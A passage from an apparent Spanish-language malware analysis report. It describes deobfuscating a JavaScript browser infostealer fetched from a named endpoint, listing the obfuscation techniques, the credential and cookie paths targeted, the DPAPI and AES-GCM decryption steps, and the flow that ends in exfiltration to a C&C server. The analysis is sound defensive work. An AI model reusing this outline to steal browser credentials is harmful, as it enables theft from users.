# El Proceso de Desofuscación

## Lo que recibí del servidor

Hice un curl al endpoint malicioso:

```bash
curl -s -X POST "https://ip-api-test.vercel.app/api/ip-check-encrypted/3aeb34a33" \
  -H "Content-Type: application/json" \
  -H "x-secret-header: secret" \
  -d '{"test":"data"}'
```

Y me devolvió 1.6 MB de esto:

```javascript
function _0x39462a(_0xc6cab5,_0x5b33f2,_0x5c6a15,_0xfbdbcd,_0x560496){
  const _0x290d43={_0x451448:0x12d};
  return _0x1331(_0xc6cab5-_0x290d43._0x451448,_0x560496);
}
// ... 1.6 millones de caracteres más de esto
```

Hermoso, ¿no?

## Estadísticas del código ofuscado

| Métrica | Valor |
|---------|-------|
| Tamaño total | 1,604,495 caracteres (~1.6 MB) |
| Variables ofuscadas | 119,400 |
| Valores hexadecimales | 147,949 |
| Strings Base64 | 2,868 |
| Funciones definidas | 102 |
| Funciones anónimas | 53 |
| Arrow functions | 7 |

## Técnicas de ofuscación identificadas

### 1. Renombrado de variables

Todas las variables se renombran a `_0x` seguido de hexadecimal:

```javascript
// Original (probablemente)
const password = decrypt(data);

// Ofuscado
const _0x39462a = _0x1331(_0xc6cab5, _0x560496);
```

### 2. Array de strings rotativo

Hay un array gigante con todos los strings del programa:

```javascript
const _0x526f = [
  'DCklu8oxWR8ooCk9W4/dTa',
  'icbJB25ZDcb1BG',
  'lcaIyMzUywvSBq',
  // ... 7,959 strings más
];
```

Y funciones que rotan este array y decodifican los strings en runtime.

### 3. Control flow flattening

El flujo del programa está "aplanado" con switches gigantes:

```javascript
while(!![]){
  switch(_0x169e42){
    case 0x0: /* código */ break;
    case 0x1: /* código */ break;
    // ... cientos de casos
  }
}
```

### 4. Dead code injection

Código que no hace nada, solo para confundir:

```javascript
if(false){
  // Código que nunca se ejecuta pero está ahí para confundir
}
```

## Lo que encontré después de desofuscar

### Módulos requeridos

```javascript
require('os')      // Info del sistema
require('fs')      // Sistema de archivos
require('crypto')  // Descifrado
require('axios')   // Envío de datos
```

### Navegadores objetivo

El código busca estos navegadores:
- Google Chrome
- Mozilla Firefox
- Microsoft Edge
- Opera
- Brave
- Vivaldi
- Iron Browser

### Rutas que busca

```javascript
"/User Data"           // Chrome, Edge, etc.
"/Default"             // Perfil por defecto
"/Login Data"          // Base de datos de contraseñas
"/Cookies"             // Cookies de sesión
"/Local State"         // Clave maestra de cifrado
"Library/Application Support"  // macOS
"AppData/Local"        // Windows
```

### Funciones de crypto detectadas

```javascript
AES          // 5 referencias
GCM          // 20 referencias (modo de cifrado)
decrypt      // 1 referencia
encrypt      // 3 referencias
masterKey    // 1 referencia
dpapi        // 1 referencia (Windows Data Protection API)
```

### Variables de entorno que busca

```javascript
process.env.USERNAME   // Nombre de usuario
process.env.HOME       // Directorio home
process.env.APPDATA    // Datos de aplicación (Windows)
process.env.LOCAL      // Datos locales
```

### Funciones de exfiltración

```javascript
axios.post(...)   // Envía datos al servidor
upload(...)       // Sube archivos
send(...)         // Envía información
```

## Strings interesantes extraídos

Después de extraer y filtrar los 7,962 strings, encontré estos:

```
"password"
"keychain"
"token"
"api-key"
"keypair"
"private_key"
"secret"
"Login Data"
"User Data"
"Local State"
"masterKey"
"encryptedKey"
```

## El flujo del malware (reconstruido)

```
1. Recopilar información del sistema
   ├── os.hostname()
   ├── os.platform()
   ├── os.homedir()
   └── process.env.*

2. Detectar navegadores instalados
   ├── Buscar en rutas conocidas
   └── Verificar existencia de archivos

3. Para cada navegador encontrado:
   ├── Leer "Local State" (clave maestra)
   ├── Descifrar clave con DPAPI (Windows) o Keychain (macOS)
   ├── Leer "Login Data" (SQLite con contraseñas)
   ├── Descifrar cada contraseña con AES-GCM
   └── Almacenar en memoria

4. Robar cookies
   ├── Leer archivo "Cookies"
   └── Descifrar valores

5. Buscar wallets de crypto
   ├── Extensiones de navegador
   └── Archivos de configuración

6. Empaquetar todo
   └── JSON con toda la información

7. Enviar al servidor C&C
   └── axios.post(server, data)
```

## Archivos generados durante el análisis

- `blackdocs/malware-code-raw.js` - El código original (1.6 MB)
- `blackdocs/malware-strings-extracted.txt` - Los strings extraídos
- `blackdocs/malware-extracted-code.json` - Código estructurado
- `blackdocs/deobfuscate-advanced.js` - Script de análisis avanzado
- `blackdocs/deobfuscate-extract-code.js` - Script de extracción
- `blackdocs/deobfuscate-malware.js` - Script de análisis inicial

Todo el análisis fue estático. No ejecuté el código malicioso en ningún momento.

---

## 🔙 Navegación

- [← Anterior: El Código Malicioso](02-codigo-malicioso.md)
- [← Volver al índice](README.md)
- [← Volver al README principal](../README.md)
- [→ Siguiente: Quiénes Están Involucrados](04-quienes-son.md)
